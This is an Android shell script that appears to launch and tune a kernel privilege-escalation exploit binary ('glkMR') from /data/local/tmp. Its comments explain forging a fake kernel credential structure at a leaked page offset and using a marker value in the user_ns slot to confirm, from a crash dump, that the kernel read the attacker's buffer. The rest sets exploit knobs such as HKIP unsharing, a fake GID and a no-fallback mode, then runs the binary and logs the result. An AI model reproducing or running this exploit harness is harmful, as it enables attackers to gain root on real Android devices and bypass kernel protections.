#!/system/bin/sh
# Fake-cred calibration with the delta-corrected offset.
#   delta = -0xE80 between the leaked page base and the skb payload, so the cred
#   copy built at buffer 0x1080 is visible to the kernel at page+0x1F00
#   (that is why the debug print names p1f04 / p1f88).
# GLK_CRED_NS_MARK puts an unmistakable word in the user_ns slot: if the oops
# register dump shows it in x0, the kernel really read our buffer at that offset.
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_CRED_FAKE=78
export GLK_FAKE_GID=2000
export GLK_CRED_PAGE_OFF=1F00
export GLK_CRED_NS_MARK=${MARK:-474c4b4d41524b31}
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=${SHIFT:-4}
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_NO_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 300 ./glkMR --load-prebuilt-profile ./profile.bin > /data/local/tmp/l5_r108.log 2>&1
sync
